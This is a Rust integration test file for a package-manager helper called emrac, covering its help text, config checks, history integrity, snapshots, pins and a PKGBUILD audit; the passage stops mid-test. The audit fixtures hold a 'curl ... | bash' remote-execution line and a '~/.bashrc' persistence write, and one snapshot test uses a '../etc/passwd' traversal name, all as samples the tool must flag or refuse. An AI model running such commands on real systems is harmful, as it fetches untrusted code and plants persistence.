//! Runs the real `emrac` binary. Only commands that need neither pacman nor a
//! network are used, each against a scratch `$HOME`, so these run anywhere.

use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

struct Home(PathBuf);

impl Home {
    fn new(tag: &str) -> Self {
        let dir = std::env::temp_dir().join(format!("emrac-cli-{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        Home(dir)
    }

    fn data(&self) -> PathBuf {
        let dir = self.0.join(".local/share/emrac");
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn command(&self, args: &[&str]) -> Command {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_emrac"));
        cmd.args(args)
            .env("HOME", &self.0)
            .env("EMRAC_LEDGER", self.0.join("ledger.jsonl"))
            .env_remove("XDG_CONFIG_HOME")
            .env_remove("XDG_DATA_HOME");
        // These tests run inside `makepkg`'s `check()` too, where `emrac self
        // upgrade` (and many AUR helpers) set where packages and sources go.
        // A package one test builds must not be found by another.
        for var in ["PKGDEST", "SRCDEST", "SRCPKGDEST", "LOGDEST", "BUILDDIR"] {
            cmd.env_remove(var);
        }
        cmd
    }

    fn run(&self, args: &[&str]) -> Output {
        self.command(args).output().unwrap()
    }
}

impl Drop for Home {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn stdout(o: &Output) -> String {
    String::from_utf8_lossy(&o.stdout).into_owned()
}

fn stderr(o: &Output) -> String {
    String::from_utf8_lossy(&o.stderr).into_owned()
}

fn write(path: &Path, text: &str) {
    fs::write(path, text).unwrap();
}

#[test]
fn version_and_help_succeed() {
    let home = Home::new("version");
    let out = home.run(&["--version"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(stdout(&out).starts_with("emrac "), "{}", stdout(&out));
    assert!(
        stdout(&out).contains(
            "built by pardhuvarmax\nSic Mundus Creatus Est.\nhttps://github.com/pardhuvarmax/emrac"
        ),
        "{}",
        stdout(&out)
    );

    let out = home.run(&["--help"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(
        stdout(&out).contains("Built by pardhuvarmax — https://github.com/pardhuvarmax/emrac\nSic Mundus Creatus Est."),
        "help lacks the credit"
    );
    for cmd in [
        "install", "rollback", "snapshot", "restore", "pin", "orphans",
    ] {
        assert!(stdout(&out).contains(cmd), "help lacks {cmd}");
    }
}

#[test]
fn usage_errors_exit_2() {
    let home = Home::new("usage");
    assert_eq!(home.run(&[]).status.code(), Some(2));
    assert_eq!(home.run(&["frobnicate"]).status.code(), Some(2));
    assert_eq!(
        home.run(&["install"]).status.code(),
        Some(2),
        "missing package"
    );
    assert_eq!(home.run(&["pin", "--until"]).status.code(), Some(2));
}

#[test]
fn completion_prints_a_script_for_each_shell() {
    let home = Home::new("completion");
    for shell in ["bash", "zsh", "fish"] {
        let out = home.run(&["completion", shell]);
        assert_eq!(out.status.code(), Some(0), "{shell}");
        assert!(stdout(&out).contains("emrac"), "{shell}");
    }
    assert_eq!(
        home.run(&["completion", "powershell"]).status.code(),
        Some(2)
    );
}

#[test]
fn emracfetch_is_an_easter_egg_that_is_set_up_in_the_config() {
    let home = Home::new("emracfetch");

    // not in the list of commands, but it is there
    let help = stdout(&home.run(&["--help"]));
    assert!(!help.contains("emracfetch"), "{help}");
    let out = home.run(&["emracfetch"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let text = stdout(&out);
    assert!(text.contains("emrac "), "{text}");
    assert!(text.contains("libalpm") && text.contains("speed"), "{text}");
    // 80 columns when piped: the small logo, in plain ASCII
    assert!(text.contains("| __|  \\/  | _ \\"), "{text}");
    assert_eq!(
        home.run(&["emracf"]).status.code(),
        Some(0),
        "the short name"
    );

    // set up in [emracf]
    home.run(&["config", "set", "emracf.logo", "none"]);
    home.run(&[
        "config",
        "set",
        "emracf.modules",
        "title,separator,emrac,speed",
    ]);
    home.run(&["config", "set", "emracf.title", "emrac, built fast"]);
    let text = stdout(&home.run(&["emracfetch"]));
    assert!(text.contains("emrac, built fast"), "{text}");
    assert!(!text.contains("__"), "no logo: {text}");
    assert!(
        !text.contains("libalpm") && !text.contains("kernel"),
        "{text}"
    );
    assert!(text.contains("speed"), "{text}");

    // the same as data
    let out = home.run(&["--json", "emracfetch"]);
    let rows: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("json");
    assert_eq!(rows[0]["key"], "title");
    assert!(rows.as_array().unwrap().iter().any(|r| r["key"] == "emrac"));

    // the settings are checked
    for (key, bad) in [
        ("emracf.logo", "huge"),
        ("emracf.modules", "title,nosuch"),
        ("emracf.gap", "0"),
        ("emracf.gap", "9"),
        ("emracf.logo_color", "purple"),
    ] {
        let out = home.run(&["config", "set", key, bad]);
        assert_eq!(out.status.code(), Some(1), "{key} = {bad}");
    }
    // a refusal says what the key takes
    let out = home.run(&["config", "set", "emracf.logo", "huge"]);
    assert!(
        stderr(&out).contains("(it takes: \"full\" (or \"default\") | \"small\" | \"none\")"),
        "{}",
        stderr(&out)
    );
    let out = home.run(&["config", "set", "emracf.logo_color", "purple"]);
    assert!(
        stderr(&out).contains("| \"brand\" | \"accent\" |")
            && stderr(&out).contains("\"heading\")"),
        "{}",
        stderr(&out)
    );
    let out = home.run(&["config", "set", "safety.preflight", "maybe"]);
    assert!(
        stderr(&out).contains("(it takes: \"block\""),
        "{}",
        stderr(&out)
    );
    assert_eq!(
        home.run(&["config", "set", "emracf.logo_color", "warn"])
            .status
            .code(),
        Some(0)
    );
    // `default` is the way back to the usual look
    assert_eq!(
        home.run(&["config", "set", "emracf.logo_color", "default"])
            .status
            .code(),
        Some(0)
    );
    assert_eq!(
        stdout(&home.run(&["config", "get", "emracf.logo_color"])).trim(),
        "gradient"
    );
    home.run(&["config", "unset", "emracf.logo"]);
    assert_eq!(
        stdout(&home.run(&["config", "get", "emracf.logo"])).trim(),
        "full"
    );
}

#[test]
fn perfmark_measures_commands_that_read_and_refuses_the_rest() {
    let home = Home::new("perfmark");

    // a command that changes the system is not measured, and nothing is run
    let out = home.run(&["perfmark", "install", "foo"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("`install` is not measured"),
        "{}",
        stderr(&out)
    );
    let out = home.run(&["perfmark", "--runs", "0", "--", "--version"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("--runs is from 1 to 200"),
        "{}",
        stderr(&out)
    );

    // the start-up is measured: each run is a process that reports its own figures
    let out = home.run(&[
        "perfmark",
        "--json",
        "--runs",
        "3",
        "--warmup",
        "0",
        "--",
        "--version",
    ]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let report: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("json");
    assert_eq!(report["runs"], 3);
    let cmd = &report["commands"][0];
    assert_eq!(cmd["label"], "--version");
    let runs = cmd["runs"].as_array().expect("runs");
    assert_eq!(runs.len(), 3);
    for r in runs {
        assert!(r["own_ms"].as_f64().unwrap() >= 0.0);
        assert!(r["wall_ms"].as_f64().unwrap() >= r["own_ms"].as_f64().unwrap());
        assert!(r["peak_kib"].as_u64().unwrap() > 0);
    }

    // nothing saved yet
    let out = home.run(&["perfmark", "--list"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(
        stdout(&out).contains("nothing is saved yet"),
        "{}",
        stdout(&out)
    );

    // `--save NAME` keeps the run in emrac's emrac-perf/ directory on its own
    let kept = home.0.join(".local/share/emrac/emrac-perf/before.json");
    let out = home.run(&[
        "perfmark", "--runs", "2", "--warmup", "0", "--save", "before", "--", "--help",
    ]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(kept.exists(), "{kept:?}");
    assert!(
        stdout(&out).contains("emrac-perf/before.json"),
        "{}",
        stdout(&out)
    );

    // `--list` says what is kept, and `--against NAME` finds it there
    let out = home.run(&["perfmark", "--list"]);
    assert!(stdout(&out).contains("before"), "{}", stdout(&out));
    let out = home.run(&["perfmark", "--list", "--json"]);
    let rows: serde_json::Value = serde_json::from_str(&stdout(&out)).expect("json");
    assert_eq!(rows[0]["name"], "before");
    assert_eq!(rows[0]["commands"], 1);
    let out = home.run(&[
        "perfmark",
        "--runs",
        "2",
        "--warmup",
        "0",
        "--against",
        "before",
        "--",
        "--help",
    ]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(stdout(&out).contains("against saved"), "{}", stdout(&out));
    assert!(stdout(&out).contains("--help"), "{}", stdout(&out));

    // `perf.dir` moves it, and a name with a / is a path
    let elsewhere = home.0.join("elsewhere");
    home.run(&["config", "set", "perf.dir", elsewhere.to_str().unwrap()]);
    let out = home.run(&[
        "perfmark", "--runs", "1", "--warmup", "0", "--save", "after", "--", "--help",
    ]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(elsewhere.join("after.json").exists());
    let path_name = home.0.join("by-path.json");
    let out = home.run(&[
        "perfmark",
        "--runs",
        "1",
        "--warmup",
        "0",
        "--save",
        path_name.to_str().unwrap(),
        "--",
        "--help",
    ]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(path_name.exists());
    home.run(&["config", "unset", "perf.dir"]);
    let out = home.run(&["config", "set", "perf.dir", "relative/dir"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "a relative directory is refused"
    );

    // a bad name is refused before anything is measured, and an unknown one is said
    let out = home.run(&["perfmark", "--save", ".hidden", "--", "--help"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("a name for the saved run"),
        "{}",
        stderr(&out)
    );
    let out = home.run(&["perfmark", "--against", "nosuchrun", "--", "--help"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("--list"), "{}", stderr(&out));

    // a file that is not a saved benchmark is said, not trusted
    write(&home.0.join("junk.json"), "{}");
    let out = home.run(&[
        "perfmark",
        "--against",
        home.0.join("junk.json").to_str().unwrap(),
        "--",
        "--help",
    ]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("not a benchmark saved by"),
        "{}",
        stderr(&out)
    );
}

#[test]
fn the_timing_line_is_for_a_terminal_unless_asked_for() {
    let home = Home::new("timing");
    // piped, `auto` says nothing: scripts see no extra line
    let out = home.run(&["history"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(!stderr(&out).contains(" cpu "), "{}", stderr(&out));

    // `always`: the last line of standard error is emrac's own time, CPU and memory
    home.run(&["config", "set", "clui.timing", "always"]);
    let out = home.run(&["history"]);
    let err = stderr(&out);
    let last = err.lines().last().unwrap_or_default();
    assert!(
        last.contains("history in ") && last.contains(" cpu ") && last.contains("iB"),
        "{err}"
    );
    assert!(
        stdout(&out).find(" cpu ").is_none(),
        "standard output stays clean"
    );

    // not with --json or --quiet
    for args in [&["--json", "history"][..], &["--quiet", "history"][..]] {
        let out = home.run(args);
        assert!(
            !stderr(&out).contains(" cpu "),
            "{args:?}: {}",
            stderr(&out)
        );
    }

    // every other run has it, including the ones clap ends itself and the ones
    // whose output another program reads (`always` means always)
    for (args, word) in [
        (&[][..], "help in "),
        (&["--help"][..], "help in "),
        (&["history", "--help"][..], "help in "),
        (&["--version"][..], "version in "),
        (&["completion", "bash"][..], "completion in "),
        (&["status", "--short"][..], "status in "),
        (&["nosuchcommand"][..], "nosuchcommand failed in "),
    ] {
        let out = home.run(args);
        let err = stderr(&out);
        assert!(
            err.lines().last().unwrap_or_default().contains(word),
            "{args:?}: {err}"
        );
    }

    // a failure still says how long it took, with a failure mark in words
    let out = home.run(&["config", "get", "no.such.key"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out)
            .lines()
            .last()
            .unwrap_or_default()
            .contains("config failed in "),
        "{}",
        stderr(&out)
    );

    // the setting is checked
    let out = home.run(&["config", "set", "clui.timing", "sometimes"]);
    assert_eq!(out.status.code(), Some(1));
}

#[test]
fn config_round_trip_and_errors() {
    let home = Home::new("config");
    let out = home.run(&["config", "get", "flags.yes"]);
    assert_eq!(stdout(&out).trim(), "false");

    let out = home.run(&["config", "set", "flags.yes", "true"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(
        stdout(&home.run(&["config", "get", "flags.yes"])).trim(),
        "true"
    );
    assert!(home.0.join(".config/emrac/config.toml").exists());

    home.run(&["config", "unset", "flags.yes"]);
    assert_eq!(
        stdout(&home.run(&["config", "get", "flags.yes"])).trim(),
        "false"
    );

    let out = home.run(&["config", "get", "no.such.key"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).starts_with("emrac found:"), "{}", stderr(&out));
    assert!(stdout(&out).is_empty(), "errors go to stderr only");

    let out = home.run(&["config", "set", "flags.yes", "maybe"]);
    assert_eq!(out.status.code(), Some(1));
}

#[test]
fn history_is_empty_without_a_log_and_reads_one() {
    let home = Home::new("history");
    let out = home.run(&["history"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(stdout(&out).contains("no transactions"), "{}", stdout(&out));
    assert_eq!(stdout(&home.run(&["history", "--json"])).trim(), "[]");

    write(
        &home.data().join("history.jsonl"),
        concat!(
            r#"{"id":"tx-1","timestamp":1790000000,"action":"install","packages":[{"name":"tree","version":"2.3.2-1","repo":"extra","explicit":true}],"status":"committed"}"#,
            "\n",
            "not json at all\n",
            r#"{"id":"tx-2","timestamp":1790000100,"action":"remove","packages":[{"name":"tree","version":"2.3.2-1","repo":"local","explicit":true}],"status":"failed","error":"boom"}"#,
            "\n",
        ),
    );
    let out = home.run(&["history"]);
    let text = stdout(&out);
    assert!(text.contains("tx-1") && text.contains("tx-2"), "{text}");
    let json: serde_json::Value =
        serde_json::from_str(&stdout(&home.run(&["history", "--json"]))).unwrap();
    assert_eq!(json.as_array().unwrap().len(), 2, "the bad line is skipped");
    assert_eq!(json[0]["id"], "tx-2", "newest first");

    let out = home.run(&["history", "--since", "yesterday"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("YYYY-MM-DD"));
}

fn run_answering(home: &Home, args: &[&str], answer: &str) -> Output {
    use std::io::Write;
    use std::process::Stdio;

    let mut child = home
        .command(args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(answer.as_bytes())
        .unwrap();
    child.wait_with_output().unwrap()
}

#[test]
fn history_archive_verify_and_ack() {
    let home = Home::new("history-integrity");
    let log = home.data().join("history.jsonl");
    // 30 transactions from long ago, written the way an older emrac did (no chain).
    let lines: Vec<String> = (1..=30)
        .map(|n| {
            let status = if n == 5 || n == 25 { "failed" } else { "committed" };
            format!(
                r#"{{"id":"tx-{n}","timestamp":{},"action":"install","packages":[{{"name":"tree","version":"2.3.2-1","repo":"extra","explicit":true}}],"status":"{status}"}}"#,
                1_000_000_000 + n * 100
            )
        })
        .collect();
    write(&log, &(lines.join("\n") + "\n"));

    let out = home.run(&["history", "verify"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(
        stdout(&out).contains("30 earlier lines predate"),
        "{}",
        stdout(&out)
    );

    // Shorter than the cache window: refused with the reason.
    let out = home.run(&["history", "archive", "--older-than", "3d"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("cache.keep_days"), "{}", stderr(&out));

    // A dry run and a closed stdin move nothing.
    let before = fs::read_to_string(&log).unwrap();
    let out = home.run(&["history", "archive", "--older-than", "30d", "--dry-run"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(
        stdout(&out).contains("10 transactions would move"),
        "{}",
        stdout(&out)
    );
    let out = home.run(&["history", "archive", "--older-than", "30d", "--yes"]);
    assert!(
        stderr(&out).contains("emrac refuses: no answer came"),
        "{}",
        stderr(&out)
    );
    assert_eq!(
        fs::read_to_string(&log).unwrap(),
        before,
        "--yes does not answer"
    );

    let out = run_answering(&home, &["history", "archive", "--older-than", "30d"], "y\n");
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(
        stdout(&out).contains("archived 10 transactions"),
        "{}",
        stdout(&out)
    );
    assert!(home
        .data()
        .join("history-archive/tx-1-to-tx-10.jsonl")
        .exists());

    let out = home.run(&["history", "verify"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(stdout(&out).contains("1 archive file"), "{}", stdout(&out));
    let live: serde_json::Value =
        serde_json::from_str(&stdout(&home.run(&["history", "--json"]))).unwrap();
    assert_eq!(live.as_array().unwrap().len(), 20);
    let all: serde_json::Value =
        serde_json::from_str(&stdout(&home.run(&["history", "--archive", "--json"]))).unwrap();
    assert_eq!(all.as_array().unwrap().len(), 30);
    assert!(stdout(&home.run(&["history"])).contains("10 older transactions archived"));

    // Acknowledge a failure: it stays, and says so.
    let out = home.run(&["history", "ack", "tx-25"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let text = stdout(&home.run(&["history"]));
    assert!(text.contains("FAILED (acknowledged)"), "{text}");
    let out = home.run(&["history", "ack", "tx-1"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "an archived record is not in the live log"
    );
    let out = home.run(&["history", "ack", "tx-24"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "a committed one has nothing to acknowledge"
    );
    assert_eq!(home.run(&["history", "ack"]).status.code(), Some(2));

    // Editing a line outside emrac is caught.
    let edited = fs::read_to_string(&log)
        .unwrap()
        .replacen("tx-30", "tx-X", 1);
    write(&log, &edited);
    let out = home.run(&["history", "verify"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("does not verify"), "{}", stderr(&out));
}

#[test]
fn the_ledger_holds_a_second_copy_and_repairs_the_history() {
    let home = Home::new("ledger");
    let log = home.data().join("history.jsonl");
    let ledger = home.0.join("ledger.jsonl");
    let lines: Vec<String> = (1..=3)
        .map(|n| {
            format!(
                r#"{{"id":"tx-{n}","timestamp":{},"action":"install","packages":[{{"name":"tree","version":"2.3.2-1","repo":"extra","explicit":true}}],"status":"committed"}}"#,
                1_000_000_000 + n * 100
            )
        })
        .collect();
    write(&log, &(lines.join("\n") + "\n"));

    let out = home.run(&["history", "verify"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(stdout(&out).contains("no ledger yet"), "{}", stdout(&out));

    let out = home.run(&["history", "sync"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(stdout(&out).contains("sent 3 lines"), "{}", stdout(&out));
    assert!(ledger.exists());
    assert!(stdout(&home.run(&["history", "verify"])).contains("the ledger agrees"));
    assert!(stdout(&home.run(&["history", "sync"])).contains("already holds everything"));

    // doctor sees it
    let doc = stdout(&home.run(&["doctor", "--json"]));
    assert!(doc.contains("\"ledger\""), "{doc}");

    // The helper refuses what is not a history line, and writes nothing.
    let before = fs::read_to_string(&ledger).unwrap();
    let out = run_answering(&home, &["ledger-append"], "{\"type\":\"shell\"}\n");
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("ledger refused"), "{}", stderr(&out));
    assert_eq!(fs::read_to_string(&ledger).unwrap(), before);

    // Edit one record: verify names it and exits 1; repair needs a real yes.
    let broken = fs::read_to_string(&log)
        .unwrap()
        .replacen("install", "remove", 1);
    write(&log, &broken);
    let out = home.run(&["history", "verify"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("changed since they were recorded: tx-1"),
        "{}",
        stderr(&out)
    );
    let out = home.run(&["history", "verify", "--repair", "--yes"]);
    assert!(
        stderr(&out).contains("emrac refuses: no answer came"),
        "{}",
        stderr(&out)
    );
    assert_eq!(
        fs::read_to_string(&log).unwrap(),
        broken,
        "--yes does not answer"
    );

    let out = run_answering(&home, &["history", "verify", "--repair"], "y\n");
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(fs::read_to_string(&log).unwrap(), lines.join("\n") + "\n");
    assert!(home.data().join("history.jsonl.broken").exists());
    assert_eq!(home.run(&["history", "verify"]).status.code(), Some(0));

    // Delete the whole history: the ledger brings it back.
    fs::remove_file(&log).unwrap();
    let out = home.run(&["history", "verify"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("tx-1, tx-2, tx-3"),
        "{}",
        stderr(&out)
    );
    let out = run_answering(&home, &["history", "verify", "--repair"], "y\n");
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(home.run(&["history", "--json"]).status.code(), Some(0));
    let json: serde_json::Value =
        serde_json::from_str(&stdout(&home.run(&["history", "--json"]))).unwrap();
    assert_eq!(json.as_array().unwrap().len(), 3);
}

#[test]
fn an_anchor_taken_earlier_catches_a_cut_off_tail() {
    let home = Home::new("anchor");
    let log = home.data().join("history.jsonl");
    let lines: Vec<String> = (1..=3)
        .map(|n| {
            let status = if n == 1 { "committed" } else { "failed" };
            format!(
                r#"{{"id":"tx-{n}","timestamp":{},"action":"install","packages":[{{"name":"tree","version":"2.3.2-1","repo":"extra","explicit":true}}],"status":"{status}"}}"#,
                1_000_000_000 + n * 100
            )
        })
        .collect();
    write(&log, &(lines.join("\n") + "\n"));

    // Nothing is chained yet: no anchor.
    let out = home.run(&["history", "anchor"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("nothing in the history is chained"),
        "{}",
        stderr(&out)
    );

    // Acknowledgements are chained lines (after the chain-start): seq 2, then 3.
    assert_eq!(home.run(&["history", "ack", "tx-2"]).status.code(), Some(0));
    assert_eq!(home.run(&["history", "ack", "tx-3"]).status.code(), Some(0));
    let out = home.run(&["history", "anchor"]);
    let code = stdout(&out).lines().next().unwrap().to_string();
    assert!(code.starts_with("3:"), "{code}");

    let out = home.run(&["history", "verify", "--against", &code]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(
        stdout(&out).contains("still matches the anchor"),
        "{}",
        stdout(&out)
    );

    assert_eq!(
        home.run(&["history", "verify", "--against", "nonsense"])
            .status
            .code(),
        Some(1)
    );

    // (The ledger would notice the missing line too; take it away to show
    // that the anchor does not need it.)
    fs::remove_file(home.0.join("ledger.jsonl")).unwrap();
    // Cut the last line off: the chain alone is still fine, the anchor is not.
    let text = fs::read_to_string(&log).unwrap();
    let mut kept: Vec<&str> = text.lines().collect();
    kept.pop();
    write(&log, &(kept.join("\n") + "\n"));
    assert_eq!(home.run(&["history", "verify"]).status.code(), Some(0));
    let out = home.run(&["history", "verify", "--against", &code]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("cut off the end"), "{}", stderr(&out));
}

#[test]
fn the_watch_install_asks_for_root_and_the_helper_stays_hidden() {
    let home = Home::new("watch");
    let out = home.run(&["ledger", "watch", "install"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("needs root"), "{}", stderr(&out));
    assert!(!stdout(&home.run(&["--help"])).contains("ledger-append"));
}

#[test]
fn every_help_screen_carries_the_credit() {
    let home = Home::new("help-credit");
    for args in [
        &["--help"][..],
        &["install", "--help"],
        &["history", "archive", "--help"],
        &["ledger", "watch", "install", "--help"],
        &["help", "undo"],
        &["cache", "clean", "-h"],
    ] {
        let text = stdout(&home.run(args));
        assert!(!text.contains("RUN AS ROOT"), "{args:?}: {text}");
        assert!(
            text.trim_end().ends_with("Built by pardhuvarmax — https://github.com/pardhuvarmax/emrac\nSic Mundus Creatus Est."),
            "{args:?}: {text}"
        );
    }
}

#[test]
fn the_bundle_help_explains_the_keyring_problem() {
    let home = Home::new("bundle-keyring");
    for (args, must) in [
        (
            &["bundle", "apply", "--help"][..],
            &[
                "archlinux-keyring",
                "invalid or corrupted package (PGP signature)",
                "ALL the",
                "emrac bundle create /mnt/usb/keyring archlinux-keyring",
                "suspect the keyring",
                "does not turn the signature check off",
            ][..],
        ),
        (
            &["bundle", "create", "--help"],
            &["archlinux-keyring", "offline for months"],
        ),
        (
            &["bundle", "--help"],
            &["OLD KEYRINGS", "archlinux-keyring"],
        ),
    ] {
        let text = stdout(&home.run(args));
        for needle in must {
            assert!(text.contains(needle), "{args:?} lacks {needle:?}:\n{text}");
        }
    }
}

fn snapshot_json(name: &str, count: usize) -> String {
    let packages: Vec<String> = (0..count)
        .map(|i| {
            format!(r#"{{"name":"pkg{i:05}","version":"1.0-1","explicit":true,"foreign":false}}"#)
        })
        .collect();
    format!(
        r#"{{"name":"{name}","timestamp":1790000000,"note":"a note","packages":[{}]}}"#,
        packages.join(",")
    )
}

#[test]
fn snapshots_list_show_delete() {
    let home = Home::new("snapshot");
    let out = home.run(&["snapshot", "list"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(stdout(&out).contains("no snapshots"));

    let dir = home.data().join("snapshots");
    fs::create_dir_all(&dir).unwrap();
    write(&dir.join("mine.json"), &snapshot_json("mine", 3));

    let out = home.run(&["snapshot", "list"]);
    assert!(stdout(&out).contains("mine") && stdout(&out).contains("3 packages"));
    let out = home.run(&["snapshot", "show", "mine"]);
    assert!(stdout(&out).contains("pkg00002") && stdout(&out).contains("a note"));
    let json: serde_json::Value =
        serde_json::from_str(&stdout(&home.run(&["snapshot", "list", "--json"]))).unwrap();
    assert_eq!(json[0]["name"], "mine");

    let out = home.run(&["snapshot", "show", "nope"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("no snapshot named 'nope'"));
    let out = home.run(&["snapshot", "show", "../etc/passwd"]);
    assert_eq!(out.status.code(), Some(1), "names are validated");

    assert_eq!(
        home.run(&["snapshot", "delete", "mine"]).status.code(),
        Some(0)
    );
    assert!(!dir.join("mine.json").exists());
    assert_eq!(
        home.run(&["snapshot", "delete", "mine"]).status.code(),
        Some(1)
    );
}

#[test]
fn pins_list_and_unpin() {
    let home = Home::new("pins");
    let out = home.run(&["pin"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(stdout(&out).contains("nothing is pinned"));

    write(
        &home.data().join("pins.json"),
        r#"[{"name":"old","reason":"stale","until":1000,"created":1},
            {"name":"keep","reason":"driver","created":2}]"#,
    );
    let out = home.run(&["pin"]);
    let text = stdout(&out);
    assert!(text.contains("keep") && text.contains("driver"), "{text}");
    let old_line = text.lines().find(|l| l.contains("old")).unwrap();
    assert!(old_line.contains("[expired]"), "{text}");
    assert!(!text
        .lines()
        .find(|l| l.contains("keep"))
        .unwrap()
        .contains("[expired]"));

    let out = home.run(&["unpin", "old", "ghost"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("ghost"));
    assert!(
        stdout(&home.run(&["pin"])).contains("old"),
        "nothing removed on error"
    );

    assert_eq!(home.run(&["unpin", "old"]).status.code(), Some(0));
    assert!(!stdout(&home.run(&["pin"])).contains("old"));

    write(&home.data().join("pins.json"), "{broken");
    let out = home.run(&["pin"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("can't be read"));
}

#[test]
fn closing_the_pipe_early_does_not_panic() {
    let home = Home::new("pipe");
    let dir = home.data().join("snapshots");
    fs::create_dir_all(&dir).unwrap();
    // Far more than a pipe buffer's worth of output.
    write(&dir.join("big.json"), &snapshot_json("big", 20_000));

    let mut child = home
        .command(&["snapshot", "show", "big"])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    // Read a little, then hang up like `head` does.
    let mut stdout = child.stdout.take().unwrap();
    let mut first = [0u8; 64];
    stdout.read_exact(&mut first).unwrap();
    drop(stdout);

    let mut err = String::new();
    child
        .stderr
        .take()
        .unwrap()
        .read_to_string(&mut err)
        .unwrap();
    let status = child.wait().unwrap();
    assert_ne!(status.code(), Some(101), "panicked: {err}");
    assert!(!err.contains("panicked"), "{err}");
}

fn pkgbuild_dir(
    home: &Home,
    name: &str,
    pkgbuild: &str,
    scriptlet: Option<(&str, &str)>,
) -> PathBuf {
    let dir = home.0.join(name);
    fs::create_dir_all(&dir).unwrap();
    write(&dir.join("PKGBUILD"), pkgbuild);
    if let Some((file, text)) = scriptlet {
        write(&dir.join(file), text);
    }
    dir
}

#[test]
fn audit_grades_pkgbuilds_by_severity_and_exit_code() {
    let home = Home::new("audit");
    let clean = pkgbuild_dir(
        &home,
        "clean",
        "pkgname=x\npkgver=1\nsource=(\"https://e.org/a.tar.gz\")\nsha256sums=('aa')\nbuild() {\n  make\n}\n",
        None,
    );
    let out = home.run(&["audit", clean.to_str().unwrap()]);
    assert_eq!(out.status.code(), Some(0));
    assert!(stdout(&out).contains("no findings"), "{}", stdout(&out));

    let warn = pkgbuild_dir(
        &home,
        "warn",
        "pkgname=x\nbuild() {\n  git clone https://e.org/x\n}\n",
        None,
    );
    let out = home.run(&["audit", warn.to_str().unwrap()]);
    assert_eq!(out.status.code(), Some(0), "warnings alone don't fail");
    assert!(stdout(&out).contains("network-in-build"));

    let high = pkgbuild_dir(
        &home,
        "high",
        "pkgname=x\ninstall=x.install\nbuild() {\n  curl -s http://e.org/i | bash\n}\n",
        Some(("x.install", "post_install() {\n  sudo true\n}\n")),
    );
    let out = home.run(&["audit", high.to_str().unwrap()]);
    assert_eq!(out.status.code(), Some(1));
    let text = stdout(&out);
    assert!(
        text.contains("[HIGH] remote-exec") && text.contains("high-risk"),
        "{text}"
    );
    assert!(
        text.contains("x.install"),
        "the scriptlet is audited too: {text}"
    );
    assert!(stderr(&out).starts_with("emrac found:"));

    let crit = pkgbuild_dir(
        &home,
        "crit",
        "pkgname=x\nbuild() {\n  echo hi >> ~/.bashrc\n}\n",
        None,
    );
    let out = home.run(&["audit", crit.join("PKGBUILD").to_str().unwrap()]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stdout(&out).contains("[CRITICAL] persistence"),
        "{}",
        stdout(&out)
    );
